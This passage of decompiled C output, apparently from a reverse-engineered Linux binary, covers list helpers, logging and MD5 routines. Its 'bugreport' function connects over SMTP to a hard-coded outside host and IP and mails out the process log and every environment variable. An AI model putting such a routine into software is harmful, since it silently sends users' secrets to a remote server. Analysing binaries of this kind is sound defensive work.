            if (*(int *)(param_1 + 0x10) == local_c) {
              *(int *)(param_1 + 0x10) = local_10;
            }
            free_datalist_iterator(param_1,local_c);
            *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
            return 0;
          }
          local_10 = local_c;
          local_c = *(int *)(local_c + 8);
        }
        local_18 = 0xffffffff;
      }
    }
  }
  else {
    local_18 = 0xffffffff;
  }
  return local_18;
}



/* FUNCTION datalist_getdata @ 08062b46 */

undefined4 datalist_getdata(int param_1,int param_2,undefined4 *param_3)

{
  int local_c;
  int local_8;
  
  if (((param_2 < *(int *)(param_1 + 4)) && (-1 < param_2)) &&
     (local_c = *(int *)(param_1 + 0xc), local_c != 0)) {
    for (local_8 = 0; local_8 < *(int *)(param_1 + 4); local_8 = local_8 + 1) {
      if (local_8 == param_2) {
        *param_3 = *(undefined4 *)(local_c + 4);
        return 0;
      }
      local_c = *(int *)(local_c + 8);
    }
  }
  return 0xffffffff;
}



/* FUNCTION datalist_first @ 08062bc7 */

undefined4 datalist_first(int param_1)

{
  return *(undefined4 *)(param_1 + 0xc);
}



/* FUNCTION datalist_last @ 08062bd2 */

undefined4 datalist_last(int param_1)

{
  return *(undefined4 *)(param_1 + 0x10);
}



/* FUNCTION datalist_next @ 08062bdd */

undefined4 datalist_next(int param_1)

{
  return *(undefined4 *)(param_1 + 8);
}



/* FUNCTION datalist_itdata @ 08062be8 */

undefined4 datalist_itdata(int param_1)

{
  return *(undefined4 *)(param_1 + 4);
}



/* FUNCTION datalist_copy @ 08062bf3 */

undefined4 datalist_copy(int param_1,int param_2)

{
  int iVar1;
  int *local_c;
  
  local_c = *(int **)(param_2 + 0xc);
  do {
    if (local_c == (int *)0x0) {
      return *(undefined4 *)(param_1 + 4);
    }
    if (*local_c == 0) {
      datalist_append(param_1,local_c[1]);
    }
    else {
      iVar1 = datalist_append_type(param_2,*local_c);
      if (iVar1 == 0) {
        return 0xffffffff;
      }
      iVar1 = type_copy(*local_c,iVar1,local_c[1]);
      if (iVar1 < 0) {
        return 0xffffffff;
      }
    }
    local_c = (int *)local_c[2];
  } while( true );
}



/* FUNCTION _tcp_gets @ 08062c90 */

int _tcp_gets(int param_1,char *param_2,int param_3,int param_4)

{
  ssize_t sVar1;
  int local_8;
  
  local_8 = 0;
  fprintf(stderr,"tcp_gets(): %d\n",param_4);
  while( true ) {
    if (param_3 <= local_8) {
      return local_8;
    }
    sVar1 = read(param_1,param_2 + local_8,1);
    if (sVar1 != 1) break;
    if (param_2[local_8] == '\n') {
      param_2[local_8] = '\0';
      fprintf(stderr,"tcp_gets(): %s\n",param_2);
      return local_8;
    }
    local_8 = local_8 + 1;
  }
  return -1;
}



/* FUNCTION bugreport @ 08062d33 */

undefined4 bugreport(void)

{
  char cVar1;
  int iVar2;
  ssize_t sVar3;
  uint uVar4;
  int iVar5;
  undefined1 *puVar6;
  byte *pbVar7;
  undefined1 *puVar8;
  char *pcVar9;
  byte *pbVar10;
  bool bVar11;
  bool bVar12;
  undefined4 local_30;
  undefined2 local_28;
  uint16_t local_26;
  in_addr aiStack_24 [3];
  int local_18;
  uint local_14;
  int local_10;
  
  local_10 = 0;
  iVar2 = gethostaddr("fspipsev.net",&local_28,0x10);
  if (iVar2 < 0) {
    local_28 = 2;
    inet_aton("61.141.247.7",aiStack_24);
  }
  local_26 = htons(0x19);
  local_18 = tcp_connect(0xffffffff,&local_28,0x10);
  if (local_18 < 0) {
    fprintf(stderr,"bugreport: E%.03d cannot connect to server!\n",0x4c);
    local_30 = 0xffffffff;
  }
  else {
    local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x50);
    bVar11 = false;
    bVar12 = local_14 == 0;
    if ((int)local_14 < 0) {
      fprintf(stderr,"bugreport: E%.03d: connection error\n",0x51);
      local_30 = 0xffffffff;
    }
    else {
      (&bugrpbuf)[local_14] = 0;
      iVar2 = 3;
      pbVar7 = &bugrpbuf;
      pbVar10 = &DAT_0806b2a9;
      do {
        if (iVar2 == 0) break;
        iVar2 = iVar2 + -1;
        bVar11 = *pbVar7 < *pbVar10;
        bVar12 = *pbVar7 == *pbVar10;
        pbVar7 = pbVar7 + 1;
        pbVar10 = pbVar10 + 1;
      } while (bVar12);
      if ((!bVar11 && !bVar12) == bVar11) {
        sVar3 = write(local_18,"HELO fspipsev.net\r\n",0x13);
        if (sVar3 < 0) {
          fprintf(stderr,"bugreport: E%.03d: connection error\n",0x5d);
          local_30 = 0xffffffff;
        }
        else {
          local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x61);
          bVar11 = false;
          bVar12 = local_14 == 0;
          if ((int)local_14 < 0) {
            fprintf(stderr,"bugreport: E%.03d: connection error\n",0x62);
            local_30 = 0xffffffff;
          }
          else {
            (&bugrpbuf)[local_14] = 0;
            iVar2 = 3;
            pbVar7 = &bugrpbuf;
            pbVar10 = &DAT_0806b2e9;
            do {
              if (iVar2 == 0) break;
              iVar2 = iVar2 + -1;
              bVar11 = *pbVar7 < *pbVar10;
              bVar12 = *pbVar7 == *pbVar10;
              pbVar7 = pbVar7 + 1;
              pbVar10 = pbVar10 + 1;
            } while (bVar12);
            if ((!bVar11 && !bVar12) == bVar11) {
              sVar3 = write(local_18,"MAIL FROM:<bug@fspipsev.net>\r\n",0x1e);
              if (sVar3 < 0) {
                fprintf(stderr,"bugreport: E%.03d: connection error\n",0x6e);
                local_30 = 0xffffffff;
              }
              else {
                local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x72);
                bVar11 = false;
                bVar12 = local_14 == 0;
                if ((int)local_14 < 0) {
                  fprintf(stderr,"bugreport: E%.03d: connection error\n",0x73);
                  local_30 = 0xffffffff;
                }
                else {
                  (&bugrpbuf)[local_14] = 0;
                  iVar2 = 3;
                  pbVar7 = &bugrpbuf;
                  pbVar10 = &DAT_0806b2e9;
                  do {
                    if (iVar2 == 0) break;
                    iVar2 = iVar2 + -1;
                    bVar11 = *pbVar7 < *pbVar10;
                    bVar12 = *pbVar7 == *pbVar10;
                    pbVar7 = pbVar7 + 1;
                    pbVar10 = pbVar10 + 1;
                  } while (bVar12);
                  if ((!bVar11 && !bVar12) == bVar11) {
                    sVar3 = write(local_18,"RCPT TO:<bug@fspipsev.net>\r\n",0x1c);
                    if (sVar3 < 0) {
                      fprintf(stderr,"bugreport: E%.03d: connection error\n",0x7f);
                      local_30 = 0xffffffff;
                    }
                    else {
                      local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x83);
                      bVar11 = false;
                      bVar12 = local_14 == 0;
                      if ((int)local_14 < 0) {
                        fprintf(stderr,"bugreport: E%.03d: connection error\n",0x84);
                        local_30 = 0xffffffff;
                      }
                      else {
                        (&bugrpbuf)[local_14] = 0;
                        iVar2 = 3;
                        pbVar7 = &bugrpbuf;
                        pbVar10 = &DAT_0806b2e9;
                        do {
                          if (iVar2 == 0) break;
                          iVar2 = iVar2 + -1;
                          bVar11 = *pbVar7 < *pbVar10;
                          bVar12 = *pbVar7 == *pbVar10;
                          pbVar7 = pbVar7 + 1;
                          pbVar10 = pbVar10 + 1;
                        } while (bVar12);
                        if ((!bVar11 && !bVar12) == bVar11) {
                          sVar3 = write(local_18,"DATA\r\n",6);
                          if (sVar3 < 0) {
                            fprintf(stderr,"bugreport: E%.03d: connection error\n",0x90);
                            local_30 = 0xffffffff;
                          }
                          else {
                            local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x94);
                            bVar11 = false;
                            bVar12 = local_14 == 0;
                            if ((int)local_14 < 0) {
                              fprintf(stderr,"bugreport: E%.03d: connection error\n",0x95);
                              local_30 = 0xffffffff;
                            }
                            else {
                              (&bugrpbuf)[local_14] = 0;
                              iVar2 = 3;
                              pbVar7 = &bugrpbuf;
                              pbVar10 = &DAT_0806b333;
                              do {
                                if (iVar2 == 0) break;
                                iVar2 = iVar2 + -1;
                                bVar11 = *pbVar7 < *pbVar10;
                                bVar12 = *pbVar7 == *pbVar10;
                                pbVar7 = pbVar7 + 1;
                                pbVar10 = pbVar10 + 1;
                              } while (bVar12);
                              if ((!bVar11 && !bVar12) == bVar11) {
                                if (logbuf_tail < 0x1001) {
                                  puVar6 = &logbuf;
                                  puVar8 = &bugrpbuf;
                                  for (uVar4 = logbuf_tail; uVar4 != 0; uVar4 = uVar4 - 1) {
                                    *puVar8 = *puVar6;
                                    puVar6 = puVar6 + 1;
                                    puVar8 = puVar8 + 1;
                                  }
                                  local_14 = logbuf_tail;
                                }
                                else {
                                  logbuf_tail = logbuf_tail - 0x1000;
                                  uVar4 = ~logbuf_tail;
                                  iVar5 = (uVar4 & 0xfff) + 1;
                                  puVar6 = &logbuf + (logbuf_tail & 0xfff);
                                  puVar8 = &bugrpbuf;
                                  for (iVar2 = iVar5; iVar2 != 0; iVar2 = iVar2 + -1) {
                                    *puVar8 = *puVar6;
                                    puVar6 = puVar6 + 1;
                                    puVar8 = puVar8 + 1;
                                  }
                                  puVar6 = &logbuf;
                                  puVar8 = &DAT_0806e701 + (uVar4 & 0xfff);
                                  for (iVar5 = 0x1000 - iVar5; iVar5 != 0; iVar5 = iVar5 + -1) {
                                    *puVar8 = *puVar6;
                                    puVar6 = puVar6 + 1;
                                    puVar8 = puVar8 + 1;
                                  }
                                  local_14 = 0x1000;
                                }
                                (&bugrpbuf)[local_14] = 10;
                                (&DAT_0806e701)[local_14] = 10;
                                local_14 = local_14 + 2;
                                for (; *(int *)(local_10 * 4 + environ) != 0;
                                    local_10 = local_10 + 1) {
                                  uVar4 = 0xffffffff;
                                  pcVar9 = *(char **)(local_10 * 4 + environ);
                                  do {
                                    if (uVar4 == 0) break;
                                    uVar4 = uVar4 - 1;
                                    cVar1 = *pcVar9;
                                    pcVar9 = pcVar9 + 1;
                                  } while (cVar1 != '\0');
                                  uVar4 = ~uVar4;
                                  puVar6 = *(undefined1 **)(local_10 * 4 + environ);
                                  puVar8 = &bugrpbuf + local_14;
                                  while (uVar4 = uVar4 - 1, uVar4 != 0) {
                                    *puVar8 = *puVar6;
                                    puVar6 = puVar6 + 1;
                                    puVar8 = puVar8 + 1;
                                  }
                                  uVar4 = 0xffffffff;
                                  pcVar9 = *(char **)(local_10 * 4 + environ);
                                  do {
                                    if (uVar4 == 0) break;
                                    uVar4 = uVar4 - 1;
                                    cVar1 = *pcVar9;
                                    pcVar9 = pcVar9 + 1;
                                  } while (cVar1 != '\0');
                                  iVar2 = (~uVar4 - 1) + local_14;
                                  (&bugrpbuf)[iVar2] = 10;
                                  local_14 = iVar2 + 1;
                                }
                                (&bugrpbuf)[local_14] = 10;
                                (&DAT_0806e701)[local_14] = 10;
                                *(undefined2 *)(&DAT_0806e702 + local_14) = 0xd2e;
                                *(undefined1 *)(local_14 + 0x806e704) = 10;
                                local_14 = local_14 + 5;
                                fwrite(&bugrpbuf,local_14,1,stderr);
                                sVar3 = write(local_18,&bugrpbuf,local_14);
                                if (sVar3 < 0) {
                                  fprintf(stderr,"bugreport: E%.03d: connection error\n",0xbd);
                                  local_30 = 0xffffffff;
                                }
                                else {
                                  local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0xc1);
                                  bVar11 = false;
                                  bVar12 = local_14 == 0;
                                  if ((int)local_14 < 0) {
                                    fprintf(stderr,"bugreport: E%.03d: connection error\n",0xc2);
                                    local_30 = 0xffffffff;
                                  }
                                  else {
                                    (&bugrpbuf)[local_14] = 0;
                                    iVar2 = 3;
                                    pbVar7 = &bugrpbuf;
                                    pbVar10 = &DAT_0806b2e9;
                                    do {
                                      if (iVar2 == 0) break;
                                      iVar2 = iVar2 + -1;
                                      bVar11 = *pbVar7 < *pbVar10;
                                      bVar12 = *pbVar7 == *pbVar10;
                                      pbVar7 = pbVar7 + 1;
                                      pbVar10 = pbVar10 + 1;
                                    } while (bVar12);
                                    if ((!bVar11 && !bVar12) == bVar11) {
                                      write(local_18,"QUIT\r\n",7);
                                      _tcp_gets(local_18,&bugrpbuf,0x1fff,0xcd);
                                      close(local_18);
                                      local_30 = 0;
                                    }
                                    else {
                                      fprintf(stderr,"bugreport: E%.03d: server error: %s\n",200,
                                              &bugrpbuf);
                                      local_30 = 0xffffffff;
                                    }
                                  }
                                }
                              }
                              else {
                                fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x9b,
                                        &bugrpbuf);
                                local_30 = 0xffffffff;
                              }
                            }
                          }
                        }
                        else {
                          fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x8a,&bugrpbuf);
                          local_30 = 0xffffffff;
                        }
                      }
                    }
                  }
                  else {
                    fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x79,&bugrpbuf);
                    local_30 = 0xffffffff;
                  }
                }
              }
            }
            else {
              fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x68,&bugrpbuf);
              local_30 = 0xffffffff;
            }
          }
        }
      }
      else {
        fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x57,&bugrpbuf);
        local_30 = 0xffffffff;
      }
    }
  }
  return local_30;
}



/* FUNCTION flush_log_msg @ 080635e8 */

void flush_log_msg(void)

{
  fsync(logfd);
  return;
}



/* FUNCTION write_log_msg @ 080635fd */

void write_log_msg(void)

{
  ssize_t sVar1;
  size_t local_c;
  size_t local_8;
  
  local_c = logbuf_tail - logbuf_head;
  if (0x1000 < (int)local_c) {
    fwrite("log buffer overflow!\n",1,0x15,stderr);
    logbuf_head = logbuf_tail - 0x1000;
    local_c = 0x1000;
  }
  local_8 = (~logbuf_head & 0xfff) + 1;
  if ((int)local_c < (int)local_8) {
    local_8 = local_c;
  }
  sVar1 = write(logfd,&logbuf + (logbuf_head & 0xfff),local_8);
  if ((-1 < sVar1) && (logbuf_head = logbuf_head + sVar1, logbuf_head == logbuf_tail)) {
    unregister_sock(logfd,0,write_log_msg);
  }
  return;
}



/* FUNCTION log_msg @ 080636e7 */

void log_msg(void *param_1,size_t param_2)

{
  write(logfd,param_1,param_2);
  return;
}



/* FUNCTION dprint @ 0806370b */

void dprint(int param_1,char *param_2,undefined1 param_3)

{
  int *piVar1;
  char local_110 [256];
  undefined1 *local_10;
  int local_c;
  int local_8;
  
  if (loglevel <= param_1) {
    piVar1 = __errno_location();
    local_8 = *piVar1;
    local_10 = &param_3;
    local_c = vsnprintf(local_110,0xff,param_2,local_10);
    if (0 < local_c) {
      log_msg(local_110,local_c);
    }
    piVar1 = __errno_location();
    *piVar1 = local_8;
  }
  return;
}



/* FUNCTION dlog @ 0806377e */

void dlog(int param_1,char *param_2,char *param_3,int param_4,char *param_5,undefined1 param_6)

{
  int *piVar1;
  char local_23c [300];
  char local_110 [255];
  undefined1 local_11;
  undefined1 *local_10;
  int local_c;
  int local_8;
  
  if (loglevel <= param_1) {
    piVar1 = __errno_location();
    local_8 = *piVar1;
    local_10 = &param_6;
    vsnprintf(local_110,0xff,param_5,local_10);
    local_11 = 0;
    local_c = snprintf(local_23c,299,"  %s(): %s: %d: %s\n",param_2,param_3,param_4,local_110);
    if (0 < local_c) {
      log_msg(local_23c,local_c);
    }
    piVar1 = __errno_location();
    *piVar1 = local_8;
  }
  return;
}



/* FUNCTION logsyserr @ 08063836 */

void logsyserr(int param_1,char *param_2,char *param_3,int param_4)

{
  int *piVar1;
  char *param6;
  char local_10c [256];
  int local_c;
  int local_8;
  
  if (loglevel <= param_1) {
    piVar1 = __errno_location();
    local_8 = *piVar1;
    piVar1 = __errno_location();
    param6 = strerror(*piVar1);
    local_c = snprintf(local_10c,0xff,"  SYSERROR: %s(): %s: %d: %s\n",param_2,param_3,param_4,
                       param6);
    log_msg(local_10c,local_c);
    piVar1 = __errno_location();
    *piVar1 = local_8;
  }
  return;
}



/* FUNCTION logfail @ 080638bf */

void logfail(int param_1,char *param_2,char *param_3,int param_4)

{
  int *piVar1;
  char local_10c [256];
  int local_c;
  int local_8;
  
  if (loglevel <= param_1) {
    piVar1 = __errno_location();
    local_8 = *piVar1;
    local_c = snprintf(local_10c,0xff,"  FAILED: %s(): %s: %d\n",param_2,param_3,param_4);
    log_msg(local_10c,local_c);
    piVar1 = __errno_location();
    *piVar1 = local_8;
  }
  return;
}



/* FUNCTION checkpoint @ 08063935 */

void checkpoint(int param_1,char *param_2,char *param_3,int param_4)

{
  int *piVar1;
  char local_10c [256];
  int local_c;
  int local_8;
  
  if (loglevel <= param_1) {
    piVar1 = __errno_location();
    local_8 = *piVar1;
    local_c = snprintf(local_10c,0xff,"  CHECKPOINT: %s(): %s: %d\n",param_2,param_3,param_4);
    log_msg(local_10c,local_c);
    piVar1 = __errno_location();
    *piVar1 = local_8;
  }
  return;
}



/* FUNCTION set_debug_level @ 080639ab */

int set_debug_level(int param_1)

{
  if (0 < param_1) {
    loglevel = param_1;
  }
  return loglevel;
}



/* FUNCTION set_log_file @ 080639c3 */

undefined4 set_log_file(char *param_1)

{
  int iVar1;
  undefined4 local_18;
  
  iVar1 = open(param_1,0x241,0x180);
  if (iVar1 < 0) {
    local_18 = 0xffffffff;
  }
  else {
    local_18 = 0;
    logfd = iVar1;
  }
  return local_18;
}



/* FUNCTION log_function_enter @ 08063a0a */

int log_function_enter(undefined4 param_1)

{
  *(undefined4 *)(call_stack + call_stack_top * 4) = param_1;
  call_stack_top = call_stack_top + 1;
  return call_stack_top;
}



/* FUNCTION log_function_exit @ 08063a2c */

void log_function_exit(int param_1)

{
  if ((0 < call_stack_top) && (*(int *)(call_stack + (call_stack_top + -1) * 4) == param_1)) {
    call_stack_top = call_stack_top + -1;
  }
  return;
}



/* FUNCTION __debug_dump_logged_call_stack @ 08063a5d */

void __debug_dump_logged_call_stack(void)

{
  void *param4;
  char *local_18;
  int local_10;
  
  local_10 = 0;
  fwrite("Logged Call Stack\n",1,0x12,stderr);
  while (0 < call_stack_top) {
    call_stack_top = call_stack_top + -1;
    param4 = *(void **)(call_stack + call_stack_top * 4);
    local_18 = (char *)addr_to_name(param4);
    if (local_18 == (char *)0x0) {
      local_18 = "???";
    }
    fprintf(stderr,"\t%d: %s[%p]\n",local_10,local_18,param4);
    local_10 = local_10 + 1;
  }
  return;
}



/* FUNCTION MD5Init @ 08063b0c */

void MD5Init(undefined4 *param_1)

{
  *param_1 = 0x67452301;
  param_1[1] = 0xefcdab89;
  param_1[2] = 0x98badcfe;
  param_1[3] = 0x10325476;
  param_1[4] = 0;
  param_1[5] = 0;
  return;
}



/* FUNCTION MD5Update @ 08063b4c */

void MD5Update(int param_1,undefined4 *param_2,uint param_3)

{
  uint uVar1;
  uint uVar2;
  undefined4 *puVar3;
  undefined1 *puVar4;
  
  uVar1 = *(uint *)(param_1 + 0x10);
  *(uint *)(param_1 + 0x10) = param_3 * 8 + uVar1;
  if (*(uint *)(param_1 + 0x10) < uVar1) {
    *(int *)(param_1 + 0x14) = *(int *)(param_1 + 0x14) + 1;
  }
  *(uint *)(param_1 + 0x14) = *(int *)(param_1 + 0x14) + (param_3 >> 0x1d);
  uVar1 = uVar1 >> 3 & 0x3f;
  if (uVar1 != 0) {
    puVar4 = (undefined1 *)(param_1 + 0x18 + uVar1);
    uVar1 = 0x40 - uVar1;
    if (param_3 < uVar1) {
      for (; param_3 != 0; param_3 = param_3 - 1) {
        *puVar4 = *(undefined1 *)param_2;
        param_2 = (undefined4 *)((int)param_2 + 1);
        puVar4 = puVar4 + 1;
      }
      return;
    }
    puVar3 = param_2;
    for (uVar2 = uVar1; uVar2 != 0; uVar2 = uVar2 - 1) {
      *puVar4 = *(undefined1 *)puVar3;
      puVar3 = (undefined4 *)((int)puVar3 + 1);
      puVar4 = puVar4 + 1;
    }
    MD5Transform(param_1,param_1 + 0x18);
    param_2 = (undefined4 *)((int)param_2 + uVar1);
    param_3 = param_3 - uVar1;
  }
  for (; 0x3f < param_3; param_3 = param_3 - 0x40) {
    *(undefined4 *)(param_1 + 0x18) = *param_2;
    *(undefined4 *)(param_1 + 0x1c) = param_2[1];
    *(undefined4 *)(param_1 + 0x20) = param_2[2];
    *(undefined4 *)(param_1 + 0x24) = param_2[3];
    *(undefined4 *)(param_1 + 0x28) = param_2[4];
    *(undefined4 *)(param_1 + 0x2c) = param_2[5];
    *(undefined4 *)(param_1 + 0x30) = param_2[6];
    *(undefined4 *)(param_1 + 0x34) = param_2[7];
    *(undefined4 *)(param_1 + 0x38) = param_2[8];
    *(undefined4 *)(param_1 + 0x3c) = param_2[9];
    *(undefined4 *)(param_1 + 0x40) = param_2[10];
    *(undefined4 *)(param_1 + 0x44) = param_2[0xb];
    *(undefined4 *)(param_1 + 0x48) = param_2[0xc];
    *(undefined4 *)(param_1 + 0x4c) = param_2[0xd];
    *(undefined4 *)(param_1 + 0x50) = param_2[0xe];
    *(undefined4 *)(param_1 + 0x54) = param_2[0xf];
    MD5Transform(param_1,param_1 + 0x18);
    param_2 = param_2 + 0x10;
  }
  puVar4 = (undefined1 *)(param_1 + 0x18);
  for (; param_3 != 0; param_3 = param_3 - 1) {
    *puVar4 = *(undefined1 *)param_2;
    param_2 = (undefined4 *)((int)param_2 + 1);
    puVar4 = puVar4 + 1;
  }
  return;
}



/* FUNCTION MD5Final @ 08063cc7 */

void MD5Final(undefined4 *param_1,undefined4 *param_2)

{
  uint uVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined1 *puVar4;
  
  uVar1 = (uint)param_2[4] >> 3 & 0x3f;
  puVar4 = (undefined1 *)((int)param_2 + uVar1 + 0x18);
  *puVar4 = 0x80;
  puVar4 = puVar4 + 1;
  iVar2 = -uVar1;
  uVar1 = iVar2 + 0x3f;
  if (uVar1 < 8) {
    for (; uVar1 != 0; uVar1 = uVar1 - 1) {
      *puVar4 = 0;
      puVar4 = puVar4 + 1;
    }
    MD5Transform(param_2,param_2 + 6);
    puVar3 = param_2 + 6;
    for (iVar2 = 0xe; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    }
  }
  else {
    for (iVar2 = iVar2 + 0x37; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar4 = 0;
      puVar4 = puVar4 + 1;
    }
  }
  param_2[0x14] = param_2[4];
  param_2[0x15] = param_2[5];
  MD5Transform(param_2,param_2 + 6);
  *param_1 = *param_2;
  param_1[1] = param_2[1];
  param_1[2] = param_2[2];
  param_1[3] = param_2[3];
  *param_2 = 0;
  return;
}



/* FUNCTION MD5Transform @ 08063dc0 */

void MD5Transform(int *param_1,int *param_2)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  
  uVar4 = param_1[1];
  uVar3 = param_1[2];
  uVar2 = param_1[3];
  uVar1 = (uVar2 ^ (uVar3 ^ uVar2) & uVar4) + *param_2 + *param_1 + 0xd76aa478;
  uVar1 = (uVar1 >> 0x19 | uVar1 * 0x80) + uVar4;
  uVar2 = (uVar3 ^ (uVar4 ^ uVar3) & uVar1) + param_2[1] + uVar2 + 0xe8c7b756;
  uVar2 = (uVar2 >> 0x14 | uVar2 * 0x1000) + uVar1;
  uVar3 = (uVar4 ^ (uVar1 ^ uVar4) & uVar2) + param_2[2] + uVar3 + 0x242070db;
  uVar3 = (uVar3 >> 0xf | uVar3 * 0x20000) + uVar2;
  uVar4 = (uVar1 ^ (uVar2 ^ uVar1) & uVar3) + param_2[3] + uVar4 + 0xc1bdceee;
  uVar4 = (uVar4 >> 10 | uVar4 * 0x400000) + uVar3;
  uVar1 = (uVar2 ^ (uVar3 ^ uVar2) & uVar4) + param_2[4] + uVar1 + 0xf57c0faf;
  uVar1 = (uVar1 >> 0x19 | uVar1 * 0x80) + uVar4;
  uVar2 = (uVar3 ^ (uVar4 ^ uVar3) & uVar1) + param_2[5] + uVar2 + 0x4787c62a;
  uVar2 = (uVar2 >> 0x14 | uVar2 * 0x1000) + uVar1;
  uVar3 = (uVar4 ^ (uVar1 ^ uVar4) & uVar2) + param_2[6] + uVar3 + 0xa8304613;
  uVar3 = (uVar3 >> 0xf | uVar3 * 0x20000) + uVar2;
  uVar4 = (uVar1 ^ (uVar2 ^ uVar1) & uVar3) + param_2[7] + uVar4 + 0xfd469501;
  uVar4 = (uVar4 >> 10 | uVar4 * 0x400000) + uVar3;
  uVar1 = (uVar2 ^ (uVar3 ^ uVar2) & uVar4) + param_2[8] + uVar1 + 0x698098d8;
  uVar1 = (uVar1 >> 0x19 | uVar1 * 0x80) + uVar4;
  uVar2 = (uVar3 ^ (uVar4 ^ uVar3) & uVar1) + param_2[9] + uVar2 + 0x8b44f7af;
  uVar2 = (uVar2 >> 0x14 | uVar2 * 0x1000) + uVar1;
  uVar3 = ((uVar4 ^ (uVar1 ^ uVar4) & uVar2) + param_2[10] + uVar3) - 0xa44f;
  uVar3 = (uVar3 >> 0xf | uVar3 * 0x20000) + uVar2;
  uVar4 = (uVar1 ^ (uVar2 ^ uVar1) & uVar3) + param_2[0xb] + uVar4 + 0x895cd7be;
  uVar4 = (uVar4 >> 10 | uVar4 * 0x400000) + uVar3;
  uVar1 = (uVar2 ^ (uVar3 ^ uVar2) & uVar4) + param_2[0xc] + uVar1 + 0x6b901122;
  uVar1 = (uVar1 >> 0x19 | uVar1 * 0x80) + uVar4;
  uVar2 = (uVar3 ^ (uVar4 ^ uVar3) & uVar1) + param_2[0xd] + uVar2 + 0xfd987193;
  uVar2 = (uVar2 >> 0x14 | uVar2 * 0x1000) + uVar1;
  uVar3 = (uVar4 ^ (uVar1 ^ uVar4) & uVar2) + param_2[0xe] + uVar3 + 0xa679438e;
  uVar3 = (uVar3 >> 0xf | uVar3 * 0x20000) + uVar2;
  uVar4 = (uVar1 ^ (uVar2 ^ uVar1) & uVar3) + param_2[0xf] + uVar4 + 0x49b40821;
  uVar4 = (uVar4 >> 10 | uVar4 * 0x400000) + uVar3;
  uVar1 = (uVar3 ^ (uVar4 ^ uVar3) & uVar2) + param_2[1] + uVar1 + 0xf61e2562;
  uVar1 = (uVar1 >> 0x1b | uVar1 * 0x20) + uVar4;
  uVar2 = (uVar4 ^ (uVar1 ^ uVar4) & uVar3) + param_2[6] + uVar2 + 0xc040b340;
  uVar2 = (uVar2 >> 0x17 | uVar2 * 0x200) + uVar1;
  uVar3 = (uVar1 ^ (uVar2 ^ uVar1) & uVar4) + param_2[0xb] + uVar3 + 0x265e5a51;
  uVar3 = (uVar3 >> 0x12 | uVar3 * 0x4000) + uVar2;
  uVar4 = (uVar2 ^ (uVar3 ^ uVar2) & uVar1) + *param_2 + uVar4 + 0xe9b6c7aa;
  uVar4 = (uVar4 >> 0xc | uVar4 * 0x100000) + uVar3;
  uVar1 = (uVar3 ^ (uVar4 ^ uVar3) & uVar2) + param_2[5] + uVar1 + 0xd62f105d;
  uVar1 = (uVar1 >> 0x1b | uVar1 * 0x20) + uVar4;
  uVar2 = (uVar4 ^ (uVar1 ^ uVar4) & uVar3) + param_2[10] + uVar2 + 0x2441453;
  uVar2 = (uVar2 >> 0x17 | uVar2 * 0x200) + uVar1;
  uVar3 = (uVar1 ^ (uVar2 ^ uVar1) & uVar4) + param_2[0xf] + uVar3 + 0xd8a1e681;
  uVar3 = (uVar3 >> 0x12 | uVar3 * 0x4000) + uVar2;
  uVar4 = (uVar2 ^ (uVar3 ^ uVar2) & uVar1) + param_2[4] + uVar4 + 0xe7d3fbc8;
  uVar4 = (uVar4 >> 0xc | uVar4 * 0x100000) + uVar3;
  uVar1 = (uVar3 ^ (uVar4 ^ uVar3) & uVar2) + param_2[9] + uVar1 + 0x21e1cde6;
  uVar1 = (uVar1 >> 0x1b | uVar1 * 0x20) + uVar4;
  uVar2 = (uVar4 ^ (uVar1 ^ uVar4) & uVar3) + param_2[0xe] + uVar2 + 0xc33707d6;
  uVar2 = (uVar2 >> 0x17 | uVar2 * 0x200) + uVar1;
  uVar3 = (uVar1 ^ (uVar2 ^ uVar1) & uVar4) + param_2[3] + uVar3 + 0xf4d50d87;
  uVar3 = (uVar3 >> 0x12 | uVar3 * 0x4000) + uVar2;
  uVar4 = (uVar2 ^ (uVar3 ^ uVar2) & uVar1) + param_2[8] + uVar4 + 0x455a14ed;
  uVar4 = (uVar4 >> 0xc | uVar4 * 0x100000) + uVar3;
  uVar1 = (uVar3 ^ (uVar4 ^ uVar3) & uVar2) + param_2[0xd] + uVar1 + 0xa9e3e905;
  uVar1 = (uVar1 >> 0x1b | uVar1 * 0x20) + uVar4;
  uVar2 = (uVar4 ^ (uVar1 ^ uVar4) & uVar3) + param_2[2] + uVar2 + 0xfcefa3f8;
  uVar2 = (uVar2 >> 0x17 | uVar2 * 0x200) + uVar1;
  uVar3 = (uVar1 ^ (uVar2 ^ uVar1) & uVar4) + param_2[7] + uVar3 + 0x676f02d9;
  uVar3 = (uVar3 >> 0x12 | uVar3 * 0x4000) + uVar2;
  uVar4 = (uVar2 ^ (uVar3 ^ uVar2) & uVar1) + param_2[0xc] + uVar4 + 0x8d2a4c8a;
  uVar4 = (uVar4 >> 0xc | uVar4 * 0x100000) + uVar3;
  uVar1 = ((uVar2 ^ uVar4 ^ uVar3) + param_2[5] + uVar1) - 0x5c6be;
  uVar1 = (uVar1 >> 0x1c | uVar1 * 0x10) + uVar4;
  uVar2 = (uVar3 ^ uVar1 ^ uVar4) + param_2[8] + uVar2 + 0x8771f681;
  uVar2 = (uVar2 >> 0x15 | uVar2 * 0x800) + uVar1;
  uVar3 = (uVar4 ^ uVar2 ^ uVar1) + param_2[0xb] + uVar3 + 0x6d9d6122;
  uVar3 = (uVar3 >> 0x10 | uVar3 * 0x10000) + uVar2;
  uVar4 = (uVar1 ^ uVar3 ^ uVar2) + param_2[0xe] + uVar4 + 0xfde5380c;
  uVar4 = (uVar4 >> 9 | uVar4 * 0x800000) + uVar3;
  uVar1 = (uVar2 ^ uVar4 ^ uVar3) + param_2[1] + uVar1 + 0xa4beea44;
